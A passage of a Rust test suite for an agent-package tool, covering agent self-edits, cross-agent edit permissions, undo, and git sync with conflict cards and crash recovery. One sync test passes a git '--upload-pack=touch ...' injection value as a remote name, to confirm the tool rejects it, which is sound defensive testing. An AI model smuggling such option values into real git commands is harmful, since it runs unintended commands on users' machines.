        copy.starts_with(ctx.agents.join("builder/files/.self-edit")),
        "{}",
        copy.display()
    );
    assert!(copy.to_string_lossy().contains("echo-ask-b1"));
    put(&copy, "tools/t.sh", "echo builder\n");
    put(
        &copy,
        "skills/k/SKILL.md",
        "---\nname: k\ndescription: a skill\n---\nDo k better.\n",
    );
    // Code applies at once for it: no card, no owner's yes
    let out = self_cmd(
        &ctx,
        &env,
        &["apply", "--agent", "echo", "--why", "a better tool"],
    );
    assert_eq!(out.code, 0, "{}", out.stderr);
    assert!(
        out.stdout.contains("echo's package (by builder)"),
        "{}",
        out.stdout
    );
    assert_eq!(read(&echo, "tools/t.sh"), "echo builder\n");
    let body = git(&echo, &["log", "-1", "--format=%B"]);
    assert!(
        body.starts_with("echo: a better tool (edited by builder)"),
        "{body}"
    );
    assert!(body.contains("Kith-Self-Edit: echo"), "{body}");
    assert!(body.contains("Kith-Edited-By: builder"), "{body}");
    assert_eq!(git(&echo, &["status", "--porcelain"]), "");
    // builder's own package is untouched
    assert_eq!(commits(&ctx.agents.join("builder/role")), 1);
    // undo takes it back, by the same agent naming the same target
    let applied = git(&echo, &["rev-parse", "HEAD"]);
    let out = self_cmd(&ctx, &env, &["undo", &applied[..10], "--agent", "echo"]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    assert_eq!(read(&echo, "tools/t.sh"), "echo one\n");
}

#[test]
fn reach_is_refused_even_for_an_agent_declaring_edits_agents() {
    let (_t, ctx) = setup();
    let echo = role_dir(&ctx);
    add_agent(&ctx, "builder", "edits_agents: true\n");
    let env = run_of("builder", "ask-b2");
    let out = self_cmd(&ctx, &env, &["begin", "--agent", "echo"]);
    let copy = PathBuf::from(out.stdout.lines().next().unwrap());
    put(&copy, "settings.json", "{\"permissions\": {}}\n");
    put(&copy, "capabilities.yaml", "edits_agents: true\n");
    let out = self_cmd(
        &ctx,
        &env,
        &["apply", "--agent", "echo", "--why", "more reach"],
    );
    assert_eq!(out.code, 1);
    assert!(out.stderr.contains("can reach"), "{}", out.stderr);
    assert_eq!(commits(&echo), 1);
}

#[test]
fn any_other_agent_naming_another_is_refused_and_a_flag_nobody_committed_grants_nothing() {
    let (_t, ctx) = setup();
    let echo = role_dir(&ctx);
    // no declaration, a false one, an indented one, a word in a comment
    for (name, caps) in [
        ("plain", "reads_others: false\n"),
        ("falsy", "edits_agents: false\n"),
        ("nested", "state:\n  edits_agents: true\n"),
        ("comment", "# edits_agents: true\n"),
    ] {
        add_agent(&ctx, name, caps);
        let out = self_cmd(&ctx, &run_of(name, "ask-x"), &["begin", "--agent", "echo"]);
        assert_eq!(out.code, 1, "{name}");
        assert!(out.stderr.contains("only"), "{name}: {}", out.stderr);
    }
    // the line in the working tree but never committed
    let wip = add_agent(&ctx, "wip", "reads_others: false\n");
    put(&wip, "capabilities.yaml", "edits_agents: true\n");
    let out = self_cmd(&ctx, &run_of("wip", "ask-y"), &["begin", "--agent", "echo"]);
    assert_eq!(out.code, 1, "{}", out.stderr);
    assert_eq!(commits(&echo), 1);
    assert!(!ctx.agents.join("wip/files").exists());
}

/// A stand-in for the host's owner socket: answers every request `{"ok": true}` and keeps the requests it saw.
fn fake_host(dir: &Path) -> (String, std::sync::Arc<std::sync::Mutex<Vec<Value>>>) {
    use std::io::{BufRead, BufReader, Write};
    let path = dir.join("ask.sock");
    let listener = std::os::unix::net::UnixListener::bind(&path).unwrap();
    let seen = std::sync::Arc::new(std::sync::Mutex::new(vec![]));
    let log = seen.clone();
    std::thread::spawn(move || {
        for mut conn in listener.incoming().flatten() {
            let mut line = String::new();
            if BufReader::new(&conn).read_line(&mut line).is_ok() {
                if let Ok(v) = serde_json::from_str::<Value>(&line) {
                    log.lock().unwrap().push(v);
                }
                let _ = conn.write_all(b"{\"ok\": true}\n");
            }
        }
    });
    (path.to_string_lossy().into_owned(), seen)
}

fn feed_file(seen: &std::sync::Mutex<Vec<Value>>) -> PathBuf {
    let seen = seen.lock().unwrap();
    let post = seen
        .iter()
        .find(|v| v["method"] == "feedPost")
        .expect("a feedPost request");
    PathBuf::from(post["file"].as_str().expect("the post carries a file"))
}

#[test]
fn the_feed_post_of_an_edit_by_another_agent_carries_a_file_from_the_posting_agents_own_folder() {
    let (t, ctx) = setup();
    add_agent(&ctx, "builder", "edits_agents: true\n");
    let (sock, seen) = fake_host(&t.0);
    let env = Env::with(&[
        ("KITH_AGENT", "builder"),
        ("KITH_ASK_ID", "ask-f1"),
        ("KITH_ASK_TOKEN", "tok"),
        ("KITH_ASK_SOCKET", &sock),
    ]);
    let out = self_cmd(&ctx, &env, &["begin", "--agent", "echo"]);
    let copy = PathBuf::from(out.stdout.lines().next().unwrap());
    put(&copy, "tools/t.sh", "echo builder\n");
    let out = self_cmd(
        &ctx,
        &env,
        &["apply", "--agent", "echo", "--why", "a better tool"],
    );
    assert_eq!(out.code, 0, "{}", out.stderr);
    assert!(!out.stdout.contains("no Feed post"), "{}", out.stdout);
    let commit = git(&role_dir(&ctx), &["rev-parse", "HEAD"]);
    let file = feed_file(&seen);
    // the host copies a post's file only from the posting agent's folder: builder's, named for the target
    assert_eq!(
        file,
        ctx.agents.join(format!(
            "builder/files/self-edits/echo-{}.diff",
            &commit[..10]
        ))
    );
    assert!(fs::read_to_string(&file).unwrap().contains("+echo builder"));
    assert!(!ctx.agents.join("echo/files/self-edits").exists());

    // an agent's own edit keeps it in its own folder, named for the commit
    let env = Env::with(&[
        ("KITH_AGENT", "echo"),
        ("KITH_ASK_ID", "ask-f2"),
        ("KITH_ASK_TOKEN", "tok"),
        ("KITH_ASK_SOCKET", &sock),
    ]);
    seen.lock().unwrap().clear();
    let out = self_cmd(&ctx, &env, &["begin"]);
    let copy = PathBuf::from(out.stdout.lines().next().unwrap());
    put(&copy, "README.md", "Be brief.\n");
    let out = self_cmd(&ctx, &env, &["apply", "--why", "be brief"]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    let commit = git(&role_dir(&ctx), &["rev-parse", "HEAD"]);
    assert_eq!(
        feed_file(&seen),
        ctx.agents
            .join(format!("echo/files/self-edits/{}.diff", &commit[..10]))
    );
}

// ---------------------------------------------------------------------------------------------------------------------
// Sync across Macs: origin is a bare repo, the other Mac a clone of it.

use super::sync::{Synced, commit_dirty_locked, open_card, pull_locked, sync_locked};

/// `setup()`'s role, with a bare `origin` marked for sync and pushed, and a clone of it as the other Mac.
fn shared() -> (Tmp, Ctx, PathBuf, PathBuf) {
    let (t, ctx) = setup();
    let dir = role_dir(&ctx);
    let bare = t.0.join("origin.git");
    git(
        &t.0,
        &[
            "init",
            "-q",
            "--bare",
            "-b",
            "main",
            &bare.to_string_lossy(),
        ],
    );
    git(&dir, &["remote", "add", "origin", &bare.to_string_lossy()]);
    git(&dir, &["config", "kith.sync", "origin"]);
    git(&dir, &["push", "-q", "origin", "main"]);
    let other = t.0.join("other");
    git(
        &t.0,
        &[
            "clone",
            "-q",
            &bare.to_string_lossy(),
            &other.to_string_lossy(),
        ],
    );
    git(&other, &["config", "user.name", "Other Mac"]);
    git(&other, &["config", "user.email", "other@example.com"]);
    (t, ctx, bare, other)
}

/// A commit on the other Mac, pushed to origin.
fn other_commits(other: &Path, path: &str, text: &str) {
    put(other, path, text);
    git(other, &["add", "-A"]);
    git(other, &["commit", "-q", "-m", &format!("other: {path}")]);
    git(other, &["push", "-q", "origin", "main"]);
}

/// A commit on this Mac (an apply, or Kai's own).
fn this_commits(dir: &Path, path: &str, text: Option<&str>, msg: &str) {
    match text {
        Some(t) => put(dir, path, t),
        None => {
            fs::remove_file(dir.join(path)).unwrap();
        }
    }
    git(dir, &["add", "-A"]);
    git(dir, &["commit", "-q", "-m", msg]);
}

fn sync_now(ctx: &Ctx) -> Synced {
    let role = Role::open(ctx, "echo").unwrap();
    let lock = lock(&role.life, LOCK_WAIT).unwrap();
    sync_locked(ctx, &role, &lock).unwrap()
}

fn origin_head(bare: &Path) -> String {
    git(bare, &["rev-parse", "main"])
}

#[test]
fn sync_leaves_a_role_alone_unless_its_origin_is_marked_as_this_installs_own() {
    let (_t, ctx, bare, _other) = shared();
    let dir = role_dir(&ctx);
    assert_eq!(sync_now(&ctx), Synced::Same);
    git(&dir, &["config", "--unset", "kith.sync"]);
    this_commits(&dir, "notes.txt", Some("more\n"), "echo: notes");
    assert!(matches!(sync_now(&ctx), Synced::NotShared(w) if w.contains("kith.sync")));
    assert_ne!(origin_head(&bare), git(&dir, &["rev-parse", "HEAD"]));
}

#[test]
fn sync_pushes_what_origin_lacks_and_fast_forwards_to_what_it_has() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    this_commits(&dir, "notes.txt", Some("from this Mac\n"), "echo: notes");
    let head = git(&dir, &["rev-parse", "HEAD"]);
    assert!(matches!(sync_now(&ctx), Synced::Pushed { replayed: 0, .. }));
    assert_eq!(origin_head(&bare), head);
    git(&other, &["pull", "-q", "--ff-only", "origin", "main"]);
    other_commits(
        &other,
        "skills/k/SKILL.md",
        "---\nname: k\ndescription: a skill\n---\nDo k there.\n",
    );
    assert!(matches!(sync_now(&ctx), Synced::Forwarded(_)));
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), origin_head(&bare));
    assert!(read(&dir, "skills/k/SKILL.md").contains("Do k there."));
    assert_eq!(git(&dir, &["status", "--porcelain"]), "");
}

#[test]
fn a_fast_forward_waits_while_kai_has_uncommitted_changes_on_a_path_origin_changed() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "tools/t.sh", "echo other\n");
    put(&dir, "tools/t.sh", "echo kai, unsaved\n");
    let before = git(&dir, &["rev-parse", "HEAD"]);
    assert!(matches!(sync_now(&ctx), Synced::Held(w) if w.contains("tools/t.sh")));
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), before);
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai, unsaved\n");
    // uncommitted work on a path origin didn't change doesn't hold it
    put(&dir, "tools/t.sh", "echo one\n");
    put(&dir, "notes.txt", "Kai is writing\n");
    assert!(matches!(sync_now(&ctx), Synced::Forwarded(_)));
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), origin_head(&bare));
    assert_eq!(read(&dir, "notes.txt"), "Kai is writing\n");
}

#[test]
fn diverged_on_different_paths_replays_this_macs_commits_onto_origin_and_pushes() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "tools/t.sh", "echo other\n");
    this_commits(
        &dir,
        "notes.txt",
        Some("from this Mac\n"),
        "echo: notes one",
    );
    this_commits(&dir, "README.md", Some("# echo\n"), "echo: readme");
    put(&dir, "scratch.txt", "Kai's untracked\n");
    assert!(matches!(sync_now(&ctx), Synced::Pushed { replayed: 2, .. }));
    let head = git(&dir, &["rev-parse", "HEAD"]);
    assert_eq!(origin_head(&bare), head);
    assert_eq!(read(&dir, "tools/t.sh"), "echo other\n");
    assert_eq!(read(&dir, "notes.txt"), "from this Mac\n");
    assert_eq!(read(&dir, "scratch.txt"), "Kai's untracked\n");
    // one by one, linear, each with its own author and message
    assert_eq!(
        git(&dir, &["log", "-3", "--format=%an|%s"]),
        "Test|echo: readme\nTest|echo: notes one\nOther Mac|other: tools/t.sh"
    );
}

#[test]
fn a_path_changed_on_both_macs_opens_the_card_and_pushes_nothing() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "notes.txt", "other notes\n");
    let theirs = origin_head(&bare);
    this_commits(&dir, "notes.txt", Some("this Mac's notes\n"), "echo: notes");
    let mine = git(&dir, &["rev-parse", "HEAD"]);
    let Synced::Carded(card) = sync_now(&ctx) else {
        panic!("no card")
    };
    assert_eq!(card.paths, vec!["notes.txt".to_owned()]);
    assert_eq!(card.local, vec![mine.clone()]);
    assert_eq!(origin_head(&bare), theirs);
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), mine);
    // while it is open: sync pauses, an apply still lands here and says so
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(
        &role,
        "skills/k/SKILL.md",
        Some("---\nname: k\ndescription: a skill\n---\nDo k well.\n"),
    );
    let applied = apply(&ctx, &role, &[c], MSG).unwrap();
    assert!(open_card(&role.life).is_some());
    assert!(matches!(sync_now(&ctx), Synced::Paused(_)));
    assert_eq!(origin_head(&bare), theirs);
    // Kai merges by hand: the card clears, and the push covers every local commit, the one applied while it was open too
    let out = Command::new("git")
        .arg("-C")
        .arg(&dir)
        .args(["merge", "-q", "--no-edit", "origin/main"])
        .output()
        .unwrap();
    assert!(!out.status.success());
    put(&dir, "notes.txt", "both notes\n");
    git(&dir, &["add", "notes.txt"]);
    git(&dir, &["commit", "-q", "--no-edit"]);
    assert!(matches!(sync_now(&ctx), Synced::Pushed { .. }));
    assert!(open_card(&role.life).is_none());
    let pushed = origin_head(&bare);
    assert_eq!(pushed, git(&dir, &["rev-parse", "HEAD"]));
    git(
        &dir,
        &["merge-base", "--is-ancestor", &applied.commit, &pushed],
    );
}

#[test]
fn a_card_is_never_cleared_while_the_role_lacks_origin_or_fails_the_checks() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "notes.txt", "other notes\n");
    this_commits(&dir, "notes.txt", Some("this Mac's notes\n"), "echo: notes");
    assert!(matches!(sync_now(&ctx), Synced::Carded(_)));
    let theirs = origin_head(&bare);
    // Kai takes origin's side, but the result fails the checks: still paused
    git(
        &dir,
        &["merge", "-q", "-X", "theirs", "--no-edit", "origin/main"],
    );
    this_commits(&dir, "agent.md", Some("no frontmatter\n"), "oops");
    assert!(matches!(sync_now(&ctx), Synced::Paused(_)));
    assert_eq!(origin_head(&bare), theirs);
    this_commits(&dir, "agent.md", Some(AGENT_MD), "fixed");
    assert!(matches!(sync_now(&ctx), Synced::Pushed { .. }));
}

#[test]
fn a_replayed_commit_that_fails_the_checks_never_reaches_origin_even_when_the_last_one_passes() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "tools/t.sh", "echo other\n");
    let theirs = origin_head(&bare);
    this_commits(&dir, "agent.md", None, "echo: no agent.md");
    this_commits(&dir, "agent.md", Some(AGENT_MD), "echo: agent.md back");
    let mine = git(&dir, &["rev-parse", "HEAD"]);
    let Synced::Carded(card) = sync_now(&ctx) else {
        panic!("no card")
    };
    assert!(
        card.why.contains("fails the package checks"),
        "{}",
        card.why
    );
    assert_eq!(origin_head(&bare), theirs);
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), mine);
}

#[test]
fn uncommitted_changes_on_a_path_the_replay_changes_open_the_card() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "tools/t.sh", "echo other\n");
    let theirs = origin_head(&bare);
    this_commits(&dir, "notes.txt", Some("mine\n"), "echo: notes");
    put(&dir, "tools/t.sh", "echo kai, unsaved\n");
    assert!(
        matches!(sync_now(&ctx), Synced::Carded(c) if c.paths == vec!["tools/t.sh".to_owned()])
    );
    assert_eq!(read(&dir, "tools/t.sh"), "echo kai, unsaved\n");
    assert_eq!(origin_head(&bare), theirs);
}

#[test]
fn a_refused_push_is_left_for_the_next_sync_and_never_forced() {
    let (_t, ctx, bare, _other) = shared();
    let dir = role_dir(&ctx);
    put(&bare, "hooks/pre-receive", "#!/bin/sh\nexit 1\n");
    Command::new("chmod")
        .arg("+x")
        .arg(bare.join("hooks/pre-receive"))
        .status()
        .unwrap();
    let theirs = origin_head(&bare);
    this_commits(&dir, "notes.txt", Some("mine\n"), "echo: notes");
    assert!(matches!(sync_now(&ctx), Synced::Rejected { .. }));
    assert_eq!(origin_head(&bare), theirs);
}

#[test]
fn a_crash_in_the_middle_of_a_fast_forward_is_recovered_by_the_next_sync() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "tools/t.sh", "echo other\n");
    let role = Role::open(&ctx, "echo").unwrap();
    // an apply that stopped after its files, as a crash leaves it; the sync recovers it first, then decides
    let c = edit(&role, "notes.txt", Some("agent notes\n"));
    let (_, new) = crash_after(&role, &[c], true, false);
    assert!(journal_present(&role.life));
    assert!(matches!(sync_now(&ctx), Synced::Pushed { replayed: 1, .. }));
    assert!(!journal_present(&role.life));
    assert_eq!(read(&dir, "notes.txt"), "agent notes\n");
    assert_eq!(read(&dir, "tools/t.sh"), "echo other\n");
    let pushed = origin_head(&bare);
    // the replay keeps the message and names the commit it was
    let was = git(&dir, &["log", "-1", "--format=%B", &new]);
    let now = git(&dir, &["log", "-1", "--format=%B", &pushed]);
    assert!(now.starts_with(was.trim_end()), "{now}");
    assert!(
        now.contains(&format!("\nKith-Replayed-From: {new}")),
        "{now}"
    );
}

#[test]
fn a_by_hand_update_from_upstream_only_fast_forwards() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    git(&dir, &["remote", "rename", "origin", "upstream"]);
    other_commits(&other, "tools/t.sh", "echo upstream\n");
    let role = Role::open(&ctx, "echo").unwrap();
    let l = lock(&role.life, LOCK_WAIT).unwrap();
    assert!(matches!(
        pull_locked(&ctx, &role, &l, "upstream").unwrap(),
        Synced::Forwarded(_)
    ));
    assert_eq!(read(&dir, "tools/t.sh"), "echo upstream\n");
    other_commits(&other, "tools/t.sh", "echo upstream 2\n");
    this_commits(&dir, "notes.txt", Some("mine\n"), "echo: notes");
    assert!(
        matches!(pull_locked(&ctx, &role, &l, "upstream").unwrap(), Synced::Held(w) if w.contains("merge by hand"))
    );
    assert_ne!(origin_head(&bare), git(&dir, &["rev-parse", "HEAD"]));
}

#[test]
fn commit_dirty_commits_kais_edits_only_when_they_pass_the_checks_and_no_one_is_editing() {
    let (_t, ctx) = setup();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let l = lock(&role.life, LOCK_WAIT).unwrap();
    fs::remove_file(dir.join("agent.md")).unwrap();
    let r = commit_dirty_locked(&ctx, &role, &l, "echo: edits").unwrap();
    assert!(matches!(r, Err(w) if w.contains("checks")));
    assert_eq!(commits(&dir), 1);
    put(&dir, "agent.md", AGENT_MD);
    put(&dir, "notes.txt", "Kai's edit\n");
    put(&dir, ".editing", "");
    let r = commit_dirty_locked(&ctx, &role, &l, "echo: edits").unwrap();
    assert!(matches!(r, Err(w) if w.contains(".editing")));
    assert_eq!(commits(&dir), 1);
    fs::remove_file(dir.join(".editing")).unwrap();
    assert_eq!(
        commit_dirty_locked(&ctx, &role, &l, "echo: edits").unwrap(),
        Ok(true)
    );
    assert_eq!(commits(&dir), 2);
    assert_eq!(
        commit_dirty_locked(&ctx, &role, &l, "echo: edits").unwrap(),
        Ok(false)
    );
}

#[test]
fn the_tick_skips_a_role_whose_lock_is_held_and_by_hand_says_the_card_is_open() {
    let (_t, ctx, _bare, other) = shared();
    let dir = role_dir(&ctx);
    let role = Role::open(&ctx, "echo").unwrap();
    let held = lock(&role.life, LOCK_WAIT).unwrap();
    let out = self_cmd(&ctx, &Env::with(&[]), &["sync", "--all", "--json"]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    let v: Value = serde_json::from_str(&out.stdout).unwrap();
    assert_eq!(v["agents"][0]["outcome"], "busy");
    drop(held);
    other_commits(&other, "notes.txt", "other notes\n");
    this_commits(&dir, "notes.txt", Some("mine\n"), "echo: notes");
    // the tick's rows carry the card, opened and paused alike: the host builds its owner item from them
    for outcome in ["carded", "paused"] {
        let out = self_cmd(&ctx, &Env::with(&[]), &["sync", "--all", "--json"]);
        let v: Value = serde_json::from_str(&out.stdout).unwrap();
        assert_eq!(v["agents"][0]["outcome"], outcome);
        let card = &v["agents"][0]["card"];
        assert_eq!(card["paths"], serde_json::json!(["notes.txt"]));
        assert!(card["why"].is_string() && card["origin"].is_string() && card["opened"].is_u64());
    }
    let out = self_cmd(
        &ctx,
        &Env::with(&[]),
        &["sync", "--agent", "echo", "--resume"],
    );
    assert_eq!(out.code, 1);
    assert!(out.stdout.contains("sync card"), "{}", out.stdout);
    let guest = Env::with(&[("KITH_PERSON", "ben")]);
    assert_eq!(self_cmd(&ctx, &guest, &["sync", "--all"]).code, 1);
}

/// A sync that moves the role to origin's content on `notes.txt` and `tools/t.sh` (a fast-forward, or with `local` a
/// replay of a commit of this Mac's on another path), where Kai edits `tools/t.sh` in the middle of the write and the put
/// back of `notes.txt` fails: the role is told nothing moved, origin's value is on disk.
fn sync_that_aborts_with_a_failed_put_back(local: bool) -> (Tmp, Ctx, Role, String) {
    let (t, ctx, _bare, other) = shared();
    let dir = role_dir(&ctx);
    put(&other, "notes.txt", "origin notes\n");
    put(&other, "tools/t.sh", "echo origin\n");
    git(&other, &["add", "-A"]);
    git(&other, &["commit", "-q", "-m", "other: two files"]);
    git(&other, &["push", "-q", "origin", "main"]);
    if local {
        this_commits(&dir, "README.md", Some("# echo\n"), "echo: readme");
    }
    let role = Role::open(&ctx, "echo").unwrap();
    let to = edit(&role, "notes.txt", Some("origin notes\n")).to;
    let from = role.work_state("notes.txt").unwrap();
    let kai = dir.clone();
    ON_PUT.set(Some(Box::new(move |path, state| {
        if path == "notes.txt" && *state == to {
            put(&kai, "tools/t.sh", "echo kai\n");
        }
        if path == "notes.txt" && *state == from {
            return Err("disk full".to_owned());
        }
        Ok(())
    })));
    let old = role.head().unwrap();
    assert!(matches!(sync_now(&ctx), Synced::Held(_)));
    assert_eq!(role.head().unwrap(), old);
    assert_eq!(read(&dir, "notes.txt"), "origin notes\n");
    (t, ctx, role, old)
}

#[test]
fn a_forward_or_replay_whose_put_back_failed_keeps_a_back_journal_and_is_only_ever_rolled_back() {
    for local in [false, true] {
        let (_t, ctx, role, old) = sync_that_aborts_with_a_failed_put_back(local);
        let dir = role_dir(&ctx);
        // cleared, origin's value would sit uncommitted at HEAD == old and the next resolve's add -A would commit it as Kai's
        assert!(read_journal(&role).unwrap().unwrap().back, "local {local}");
        ON_PUT.set(None);
        // Kai takes his edit back: every path holds old or new, so an unmarked journal would roll forward
        put(&dir, "tools/t.sh", "echo one\n");
        let lock = lock(&role.life, LOCK_WAIT).unwrap();
        assert!(matches!(recover(&role, &lock), Ok(Recovered::Back(_))));
        drop(lock);
        assert_eq!(role.head().unwrap(), old);
        assert_eq!(read(&dir, "notes.txt"), "Kai's notes\n");
        assert_eq!(read(&dir, "tools/t.sh"), "echo one\n");
        assert!(!journal_present(&role.life));
        // the next sync decides afresh and lands it
        assert!(matches!(
            sync_now(&ctx),
            Synced::Forwarded(_) | Synced::Pushed { .. }
        ));
        assert_eq!(read(&dir, "notes.txt"), "origin notes\n");
    }
}

#[test]
fn undo_by_the_id_the_feed_showed_still_works_after_sync_replayed_the_edit() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    let env = Env::with(&[
        ("KITH_AGENT", "echo"),
        ("KITH_ASK_ID", "ask-6"),
        ("KITH_BIN", "/usr/bin/true"),
    ]);
    let role = Role::open(&ctx, "echo").unwrap();
    let c = edit(&role, "skills/learned/x.md", Some("one\n"));
    let applied = apply(&ctx, &role, &[c], MSG).unwrap();
    other_commits(&other, "tools/t.sh", "echo other\n");
    assert!(matches!(sync_now(&ctx), Synced::Pushed { replayed: 1, .. }));
    let replayed = origin_head(&bare);
    assert_ne!(replayed, applied.commit);
    assert!(
        git(&dir, &["log", "-1", "--format=%B", &replayed])
            .ends_with(&format!("Kith-Replayed-From: {}", applied.commit))
    );
    // the old id (full or short) is not in HEAD's history, yet it is the one the Feed post and the report printed
    for id in [applied.commit.clone(), applied.commit[..10].to_owned()] {
        let out = self_cmd(&ctx, &env, &["undo", &id]);
        assert_eq!(out.code, 0, "{id}: {}", out.stderr);
        assert!(!dir.join("skills/learned/x.md").exists());
        assert!(
            git(&dir, &["log", "-1", "--format=%B"]).contains(&format!("Kith-Undo: {replayed}"))
        );
        // back to where it was, for the next id
        git(&dir, &["reset", "-q", "--hard", &replayed]);
    }
    // an id nothing replayed from is still refused
    let out = self_cmd(&ctx, &env, &["undo", "abcdef0123"]);
    assert_eq!(out.code, 1);
    assert!(
        out.stderr.contains("no commit abcdef0123"),
        "{}",
        out.stderr
    );
}

#[test]
fn sync_from_takes_only_a_remote_the_role_has_and_a_run_syncs_only_its_own_role() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    other_commits(&other, "tools/t.sh", "echo other\n");
    let before = git(&dir, &["rev-parse", "HEAD"]);
    let path = bare.to_string_lossy().into_owned();
    for from in [
        "--upload-pack=touch /tmp/kith-self-from-test",
        path.as_str(),
        "https://example.com/x.git",
        "nosuchremote",
    ] {
        let out = self_cmd(
            &ctx,
            &Env::with(&[]),
            &[
                "sync",
                "--agent",
                "echo",
                &format!("--from={from}"),
                "--json",
            ],
        );
        assert_eq!(out.code, 1, "{from}");
        assert!(
            out.stdout.contains("--from takes the name of a remote"),
            "{}",
            out.stdout
        );
    }
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), before);
    // a run is held to its own role, as the other verbs are; the tick and kith-pkg run without KITH_AGENT
    let run = owner("ask-7");
    for args in [&["sync", "--agent", "builder"][..], &["sync", "--all"][..]] {
        let out = self_cmd(&ctx, &run, args);
        assert_eq!(out.code, 1, "{args:?}");
        assert!(
            out.stderr.contains("syncs only echo's own role"),
            "{}",
            out.stderr
        );
    }
    let out = self_cmd(&ctx, &run, &["sync", "--agent", "echo", "--json"]);
    assert_eq!(out.code, 0, "{}", out.stderr);
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), origin_head(&bare));
}

#[test]
fn a_run_declaring_edits_agents_syncs_the_agent_it_names_and_any_other_run_is_refused() {
    let (_t, ctx, bare, other) = shared();
    let dir = role_dir(&ctx);
    add_agent(&ctx, "builder", "edits_agents: true\n");
    add_agent(&ctx, "plain", "reads_others: false\n");
    other_commits(&other, "tools/t.sh", "echo other\n");
    // an agent that doesn't declare it is held to its own role, as the other verbs are
    let out = self_cmd(
        &ctx,
        &run_of("plain", "ask-p"),
        &["sync", "--agent", "echo", "--json"],
    );
    assert_eq!(out.code, 1, "{}", out.stderr);
    assert!(
        out.stderr.contains("syncs only plain's own role"),
        "{}",
        out.stderr
    );
    assert_ne!(git(&dir, &["rev-parse", "HEAD"]), origin_head(&bare));
    // builder's run syncs echo's role, but never all of them
    let builder = run_of("builder", "ask-b");
    let out = self_cmd(&ctx, &builder, &["sync", "--agent", "echo", "--json"]);
    assert_eq!(out.code, 0, "{}{}", out.stdout, out.stderr);
    assert_eq!(git(&dir, &["rev-parse", "HEAD"]), origin_head(&bare));
    let out = self_cmd(&ctx, &builder, &["sync", "--all"]);
    assert_eq!(out.code, 1);
    assert!(out.stderr.contains("all of them"), "{}", out.stderr);
}
